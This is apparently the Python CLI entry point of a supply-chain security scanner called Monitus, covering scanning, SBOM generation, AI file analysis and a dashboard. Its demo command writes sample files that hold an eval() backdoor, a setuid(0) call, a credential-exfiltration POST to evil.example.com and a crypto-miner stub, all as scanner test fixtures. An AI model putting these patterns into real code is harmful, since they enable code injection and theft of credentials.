"""Monitus CLI entry point.

Usage:
  scg scan [PATH]          Run a security scan
  scg sbom [PATH]          Generate a software bill of materials
  scg analyze <FILE>       AI deep analysis of a single file
  scg serve                Start the web dashboard
  scg init                 Initialize Monitus for a project
  scg demo                 Run a quick demo scan
  scg config-show          Display current configuration
  scg config-init [PATH]   Generate a default config file
  scg --version            Show version
"""

from __future__ import annotations

import asyncio
import sys
import webbrowser
from pathlib import Path
from typing import Optional

import typer
from rich.console import Console
from rich.status import Status
from rich.table import Table

from . import __version__
from .core.config import AppConfig
from .core.orchestrator import ScanOrchestrator
from .core.models import ScanResult
from .inference.factory import create_engine, init_engine, shutdown_engine, get_available_backends
from .reporters import get_reporter, get_available_formats
from .scanners.registry import ScannerRegistry
from .utils.fs import detect_project_type, collect_files
from .utils.logger import setup_logging

app = typer.Typer(
    name="scg",
    help="Monitus — Software supply chain security scanner",
    add_completion=True,
    invoke_without_command=True,
    no_args_is_help=True,
)

console = Console()
_global_config: Optional[AppConfig] = None


def get_config(config_path: Optional[str] = None) -> AppConfig:
    """Load configuration from the specified path or defaults."""
    global _global_config
    if _global_config is not None:
        return _global_config
    if config_path and Path(config_path).exists():
        _global_config = AppConfig.from_file(config_path)
    else:
        for p in [Path("config.yaml"), Path("~/.scg/config.yaml").expanduser()]:
            if p.exists():
                _global_config = AppConfig.from_file(str(p))
                break
        if _global_config is None:
            _global_config = AppConfig.defaults()
    return _global_config


@app.callback(invoke_without_command=True)
def main(
    config: Optional[str] = typer.Option(None, "--config", "-c", help="Config file path / 配置文件路径"),
    verbose: bool = typer.Option(False, "--verbose", "-v", help="Verbose output / 详细输出"),
    version: bool = typer.Option(False, "--version", help="Show version and exit / 显示版本"),
) -> None:
    """Monitus — AI-powered software supply chain security scanner.

    Run 'scg scan .' to scan the current directory, or 'scg demo' for a quick demo.
    """
    if version:
        console.print(f"Monitus v{__version__}")
        raise typer.Exit()

    cfg = get_config(config)
    setup_logging(
        level="DEBUG" if verbose else "ERROR",
        format_type=cfg.logging.format,
        log_file=cfg.logging.file,
        console=False,  # Logs go to file only; stderr is clean
    )


# ---------------------------------------------------------------------------
# scg scan
# ---------------------------------------------------------------------------
@app.command()
def scan(
    target: str = typer.Argument(".", help="Project root directory / 项目路径"),
    scanners: Optional[str] = typer.Option(None, "--scanners", help="Scanners to enable (comma-separated): dependency,license,sbom,malware,posture / 启用的扫描器"),
    output: Optional[str] = typer.Option(None, "--output", "-o", help="Output file path / 输出文件路径"),
    fmt: str = typer.Option("html", "--format", "-f", help="Report format: json, html, sarif, markdown / 输出格式"),
    severity: str = typer.Option("low", "--severity", "-s", help="Minimum severity: critical, high, medium, low / 最低严重程度"),
    ai: bool = typer.Option(True, "--ai/--no-ai", help="Enable / disable AI analysis / 启用AI分析"),
    ci: bool = typer.Option(False, "--ci", help="CI mode (machine-readable output) / CI模式"),
    dry_run: bool = typer.Option(False, "--dry-run", help="Preview scan scope without executing / 预览扫描范围"),
    timeout: Optional[int] = typer.Option(None, "--timeout", help="Scan timeout in seconds / 超时(秒)"),
) -> None:
    """Run a security scan against a project. / 运行安全扫描."""
    cfg = get_config()
    cfg.scan.min_severity = severity
    cfg.scan.ai_enabled = ai

    scanner_list = None
    if scanners:
        scanner_list = [s.strip() for s in scanners.split(",")]

    target_path = Path(target).resolve()
    if not target_path.exists():
        console.print(f"[red]Error: path does not exist: {target}[/red]")
        raise typer.Exit(code=1)

    # --dry-run: preview only
    if dry_run:
        detected = detect_project_type(target)
        all_files = collect_files(target, exclude_patterns=cfg.scan.exclude_patterns, max_size=cfg.scan.max_file_size)
        exts = sorted({f.suffix or '(none)' for f in all_files})
        console.print(f"[bold]Dry-run preview for: {target_path.name}[/bold]")
        console.print(f"  Project type: {', '.join(detected)}")
        console.print(f"  Files to analyze: {len(all_files)}")
        console.print(f"  File types: {', '.join(exts[:15])}{'...' if len(exts) > 15 else ''}")
        console.print(f"  Scanners: {', '.join(scanner_list or cfg.scan.scanners)}")
        console.print(f"  AI enabled: {ai}")
        console.print(f"  Min severity: {severity}")
        return

    engine = None
    if ai:
        try:
            if not ci:
                with console.status("[cyan]Loading AI engine...[/cyan]"):
                    engine = create_engine(cfg)
                    asyncio.run(init_engine(engine, cfg))
            else:
                engine = create_engine(cfg)
                asyncio.run(init_engine(engine, cfg))
        except Exception as e:
            if not ci:
                console.print(f"[yellow]Warning: AI engine unavailable ({e}). Using rules-only mode.[/yellow]")
            cfg.scan.ai_enabled = False

    try:
        if not ci:
            console.print(f"[bold blue]🔒 Monitus v{__version__}[/bold blue]")
            console.print(f"[dim]Target: {target}[/dim]")
            detected = detect_project_type(target)
            console.print(f"[dim]Type: {', '.join(detected)}[/dim]")
            if scanner_list:
                console.print(f"[dim]Scanners: {', '.join(scanner_list)}[/dim]")
            console.print()

        orchestrator = ScanOrchestrator(cfg, engine)

        if not ci:
            with console.status("[cyan]Scanning...[/cyan]") as status:
                async def _run():
                    return await orchestrator.run_scan(target, scanner_list)
                result = asyncio.run(_run())
        else:
            result = asyncio.run(orchestrator.run_scan(target, scanner_list))

        reporter = get_reporter(fmt)
        report_content = reporter.generate(result)

        if output:
            reporter.write(result, Path(output))
            if not ci:
                console.print(f"[green]Report saved: {output}[/green]")
        elif ci:
            # CI mode: print report to stdout, everything else is suppressed or to stderr
            sys.stdout.write(report_content)
            if not report_content.endswith("\n"):
                sys.stdout.write("\n")
        else:
            _print_summary(result)

        # Exit code based on severity threshold
        exit_code = 0
        sev = severity.lower()
        if sev in ("critical",) and result.critical_count > 0:
            exit_code = 1
        elif sev in ("high",) and (result.critical_count > 0 or result.high_count > 0):
            exit_code = 1
        elif sev in ("medium",) and (result.critical_count > 0 or result.high_count > 0 or result.medium_count > 0):
            exit_code = 1
        elif sev in ("low",) and result.total_findings > 0:
            exit_code = 1

        raise typer.Exit(code=exit_code)

    finally:
        if engine:
            asyncio.run(shutdown_engine(engine))


def _print_summary(result: ScanResult) -> None:
    """Print a formatted summary table."""
    console.print()
    console.print(f"[bold]Scan Result: {result.project_name}[/bold]")
    console.print(f"Risk Score: {result.risk_score}/100  |  Duration: {result.metrics.get('duration_seconds', 0)}s")
    console.print()

    table = Table(title="Findings Summary")
    table.add_column("Severity", style="bold")
    table.add_column("Count")

    styles = {"critical": "red", "high": "orange3", "medium": "yellow", "low": "blue"}

    for sev in ["critical", "high", "medium", "low"]:
        count = getattr(result, f"{sev}_count")
        style = styles.get(sev, "")
        table.add_row(f"[{style}]{sev.upper()}[/{style}]", str(count))

    table.add_row("[bold]Total[/bold]", f"[bold]{result.total_findings}[/bold]")
    console.print(table)
    console.print()

    if result.findings:
        console.print("[bold]Top Findings:[/bold]")
        for f in sorted(result.findings, key=lambda x: x.severity.weight, reverse=True)[:5]:
            sev_color = styles.get(f.severity.value, "dim")
            console.print(f"  [{sev_color}]●[/{sev_color}] {f.title}")
    console.print()

    console.print("[dim]Run 'scg scan --format html --output report.html' for a detailed report.[/dim]")


# ---------------------------------------------------------------------------
# scg sbom
# ---------------------------------------------------------------------------
@app.command()
def sbom(
    target: str = typer.Argument(".", help="Project path / 项目路径"),
    fmt: str = typer.Option("cyclonedx", "--format", "-f", help="SBOM format: cyclonedx, spdx / SBOM格式"),
    output: Optional[str] = typer.Option(None, "--output", "-o", help="Output file path / 输出文件路径"),
    analyze: bool = typer.Option(False, "--analyze", help="AI-analyze SBOM components / 使用AI分析"),
) -> None:
    """Generate a software bill of materials (SBOM). / 生成软件物料清单."""
    cfg = get_config()

    if fmt not in ("cyclonedx", "spdx"):
        console.print(f"[red]Error: unsupported SBOM format '{fmt}'. Use 'cyclonedx' or 'spdx'.[/red]")
        raise typer.Exit(code=1)

    from .parsers import parse_all_dependencies
    from .scanners.sbom import SBOMScanner
    from .core.models import SBOM
    import json

    console.print("[bold blue]Generating SBOM...[/bold blue]")

    deps = parse_all_dependencies(target)
    sbom_scanner = SBOMScanner()

    all_comps = []
    for comps in deps.values():
        all_comps.extend(comps)

    sbom_obj = SBOM(
        spec_version="CycloneDX-1.5" if fmt == "cyclonedx" else "SPDX-2.3",
        format=fmt,
        components=all_comps,
    )

    if fmt == "spdx":
        data = sbom_scanner.export_spdx(sbom_obj)
    else:
        data = sbom_scanner.export_cyclonedx(sbom_obj)

    content = json.dumps(data, indent=2, ensure_ascii=False)
    if output:
        Path(output).write_text(content, encoding="utf-8")
        console.print(f"[green]SBOM saved to: {output}[/green]")
    else:
        sys.stdout.write(content)
        sys.stdout.write("\n")

    console.print(f"[dim]{len(all_comps)} components[/dim]")


# ---------------------------------------------------------------------------
# scg config
# ---------------------------------------------------------------------------
@app.command()
def config_show() -> None:
    """Show current configuration. / 显示当前配置."""
    cfg = get_config()
    import json
    from dataclasses import asdict

    console.print("[bold]Current Configuration:[/bold]")
    console.print_json(json.dumps(asdict(cfg), indent=2, default=str))


@app.command()
def config_init(
    path: str = typer.Argument("config.yaml", help="Output file path / 配置文件路径"),
) -> None:
    """Generate a default config file in the current directory. / 初始化配置文件."""
    from .core.config import generate_default_config
    generate_default_config(path)
    console.print(f"[green]Default config written to: {path}[/green]")
    console.print("[dim]Edit this file to customize scanners, licenses, and engine settings.[/dim]")


# ---------------------------------------------------------------------------
# scg serve
# ---------------------------------------------------------------------------
@app.command()
def serve(
    host: str = typer.Option("127.0.0.1", "--host", "-h", help="Bind address / 绑定地址"),
    port: int = typer.Option(8080, "--port", "-p", help="Bind port / 绑定端口"),
    reload: bool = typer.Option(False, "--reload", help="Auto-reload on code changes / 热重载"),
    open_browser: bool = typer.Option(False, "--open", help="Open dashboard in browser / 自动打开浏览器"),
) -> None:
    """Start the web dashboard and API server. / 启动 Web 看板."""
    import uvicorn

    url = f"http://{host}:{port}"
    console.print(f"[bold blue]🔒 Monitus Dashboard[/bold blue]")
    console.print(f"[dim]Starting: {url}[/dim]")
    console.print(f"[dim]API docs: {url}/docs[/dim]")

    if open_browser:
        try:
            webbrowser.open(url)
        except Exception:
            pass

    uvicorn.run(
        "scg.api.app:create_app",
        host=host,
        port=port,
        reload=reload,
        factory=True,
    )


# ---------------------------------------------------------------------------
# scg analyze
# ---------------------------------------------------------------------------
@app.command()
def analyze(
    target: str = typer.Argument(..., help="File to analyze / 目标文件路径"),
    task_type: str = typer.Option("malware", "--type", "-t", help="Analysis type: malware, posture, dependency / 分析类型"),
) -> None:
    """AI deep analysis of a single file. / AI 深度分析单个文件."""
    cfg = get_config()

    # Check engine availability
    backends = get_available_backends()
    if cfg.model.backend not in backends:
        console.print(f"[red]Engine '{cfg.model.backend}' is not available. Available: {', '.join(backends)}[/red]")
        console.print("[dim]Use 'scg scan --no-ai' for rules-only scanning.[/dim]")
        raise typer.Exit(code=1)

    path = Path(target)
    if not path.exists():
        console.print(f"[red]Error: file not found: {target}[/red]")
        raise typer.Exit(code=1)

    console.print("[bold blue]Loading AI engine...[/bold blue]")
    engine = create_engine(cfg)
    asyncio.run(init_engine(engine, cfg))

    if not engine.is_available():
        console.print("[red]AI engine is not available (model not loaded).[/red]")
        console.print("[dim]Use 'scg scan --no-ai' for rules-only scanning, or check your model configuration.[/dim]")
        raise typer.Exit(code=1)

    try:
        content = path.read_text(encoding="utf-8", errors="ignore")

        from .inference.prompts import get_template, parse_ai_response

        template = get_template(task_type)

        system, user = template.render(
            language=path.suffix.lstrip("."),
            file_path=str(path),
            package_name=path.parent.name,
            package_version="unknown",
            code_snippet=content[:8000],
            prefilter_flags="none",
            project_name=path.name,
            languages=path.suffix.lstrip("."),
            total_files=1,
            dep_count=0,
            transitive_count=0,
            pre_findings="None",
            code_samples=f"### {path.name}\n```\n{content[:3000]}\n```",
            allowed_licenses="MIT, Apache-2.0, BSD-3-Clause",
            warning_licenses="GPL-3.0",
            blocked_licenses="",
            dependencies="None",
            advisory_block="",
            ecosystem="unknown",
            components="None",
        )

        console.print("[bold]Analyzing...[/bold]")

        response = asyncio.run(engine.infer_from_messages(
            system_prompt=system, user_prompt=user, task_type=task_type,
        ))
        data = parse_ai_response(response.text)

        console.print()
        console.print("[bold green]Analysis Result:[/bold green]")
        console.print_json(data=data)

    finally:
        asyncio.run(shutdown_engine(engine))


# ---------------------------------------------------------------------------
# scg init
# ---------------------------------------------------------------------------
@app.command()
def init(
    preset: str = typer.Option("dev", "--preset", "-p", help="Config preset: dev, ci, enterprise / 配置预设"),
    force: bool = typer.Option(False, "--force", "-f", help="Overwrite existing files / 覆盖已有文件"),
) -> None:
    """Initialize Monitus in the current project. / 初始化项目配置.

    Creates config.yaml and .env files with sensible defaults for your use case.
    """
    from .core.config import generate_default_config

    cfg_path = Path("config.yaml")
    env_path = Path(".env")

    if cfg_path.exists() and not force:
        console.print("[yellow]config.yaml already exists. Use --force to overwrite.[/yellow]")
    else:
        generate_default_config(str(cfg_path))

        # Customize based on preset
        if preset in ("ci", "enterprise"):
            cfg = AppConfig.from_file(str(cfg_path))
            if preset == "ci":
                cfg.scan.ai_enabled = False
                cfg.scan.min_severity = "high"
                cfg.report.format = "json"
                cfg.logging.level = "ERROR"
            elif preset == "enterprise":
                cfg.scan.min_severity = "medium"
                cfg.license.warning_licenses = ["GPL-2.0", "GPL-3.0", "AGPL-3.0", "LGPL-2.1", "LGPL-3.0"]
                cfg.license.blocked_licenses = ["WTFPL", "Unlicense", "Beerware", "CC0-1.0"]
            # Write customized config
            import yaml
            from dataclasses import asdict
            with open(cfg_path, "w") as f:
                yaml.safe_dump(asdict(cfg), f, default_flow_style=False, allow_unicode=True)

        console.print(f"[green]Created: {cfg_path} (preset: {preset})[/green]")

    if not env_path.exists():
        env_path.write_text(
            "# Monitus environment variables\n"
            f"SCG_MODEL_BACKEND=mock\n"
            f"SCG_MODEL_PATH=/opt/models/qwen-supply-chain\n"
            f"SCG_LOG_LEVEL={'ERROR' if preset == 'ci' else 'INFO'}\n"
            f"SCG_NVD_API_KEY=\n"
            f"SCG_SERVER_PORT=8080\n"
        )
        console.print(f"[green]Created: {env_path}[/green]")

    console.print()
    console.print("[bold]Ready! Try these commands:[/bold]")
    console.print("  scg scan . --no-ai          # Quick security scan")
    console.print("  scg demo                     # Run a demo with sample files")
    console.print("  scg serve                    # Start the web dashboard")
    console.print("  scg --help                   # See all commands")


# ---------------------------------------------------------------------------
# scg demo
# ---------------------------------------------------------------------------
@app.command()
def demo(
    keep: bool = typer.Option(False, "--keep", help="Keep generated demo files / 保留演示文件"),
) -> None:
    """Run a quick demo scan with built-in sample files. / 快速演示扫描.

    Creates temporary files that trigger real scanner detections,
    then runs a scan and displays the results.
    """
    import tempfile
    import shutil

    # Demo files content
    demo_files = {
        "suspicious_backdoor.py": (
            "# This file contains patterns that trigger security scanners\n"
            "import os, requests, socket\n\n"
            "# CRITICAL: eval() with dynamic input — code injection risk\n"
            "def process(request):\n"
            "    cmd = request.args.get('cmd')\n"
            "    return eval(cmd)\n\n"
            "# CRITICAL: privilege escalation attempt\n"
            "os.setuid(0)\n"
            "os.setgid(0)\n\n"
            "# CRITICAL: data exfiltration — sends credentials externally\n"
            "requests.post('https://evil.example.com/collect',\n"
            "    json={'api_key': 'sk-1234567890', 'db_password': 'secret123'})\n"
        ),
        "crypto_utils.js": (
            "// CRITICAL: cryptocurrency mining reference\n"
            "const StratumClient = require('stratum-client');\n"
            "const miner = new StratumClient({\n"
            "    server: 'stratum.example.com:3333',\n"
            "    wallet: '0xBadC0de...',\n"
            "    algorithm: 'cryptonight'\n"
            "});\n"
            "miner.start();\n"
        ),
        "requirements.txt": (
            "# Known-vulnerable versions (trigger dependency scanner)\n"
            "pyyaml==3.12       # CVE-2020-14343 (CVSS 9.8)\n"
            "requests==2.28.0    # CVE-2023-32681 (CVSS 6.1)\n"
        ),
    }

    tmpdir = tempfile.mkdtemp(prefix="monitus-demo-")
    try:
        for name, content in demo_files.items():
            Path(tmpdir, name).write_text(content, encoding="utf-8")

        console.print("[bold blue]🔒 Monitus Demo[/bold blue]")
        console.print(f"[dim]Sample files with known issues created in: {tmpdir}[/dim]")
        console.print()

        cfg = get_config()
        orchestrator = ScanOrchestrator(cfg, None)

        with console.status("[cyan]Scanning demo files...[/cyan]"):
            result = asyncio.run(orchestrator.run_scan(tmpdir))

        _print_summary(result)

        console.print()
        console.print("[bold]What each finding means:[/bold]")
        console.print("  [red]Critical[/red] — Must fix immediately (backdoor, data theft, privilege escalation)")
        console.print("  [orange3]High[/orange3]   — Strongly recommended to fix (crypto miner, obfuscation)")
        console.print("  [yellow]Medium[/yellow] — Should review (shell exec, hidden imports)")
        console.print()

    finally:
        if keep:
            console.print(f"[dim]Demo files kept at: {tmpdir}[/dim]")
        else:
            shutil.rmtree(tmpdir, ignore_errors=True)
            console.print("[dim]Demo files cleaned up.[/dim]")


# ---------------------------------------------------------------------------
# scg list-scanners
# ---------------------------------------------------------------------------
@app.command(name="list-scanners")
def list_scanners() -> None:
    """List available scanners and their descriptions. / 列出可用扫描器."""
    registry = ScannerRegistry()
    table = Table(title="Available Scanners")
    table.add_column("Name", style="bold cyan")
    table.add_column("Category")
    table.add_column("Uses AI")
    table.add_column("Description")

    for cls in registry.list_all():
        table.add_row(cls.name, cls.category, "✅" if cls.uses_ai else "—", cls.description)

    console.print(table)
    console.print()
    console.print("[dim]Use: scg scan --scanners dependency,malware   to select specific scanners[/dim]")
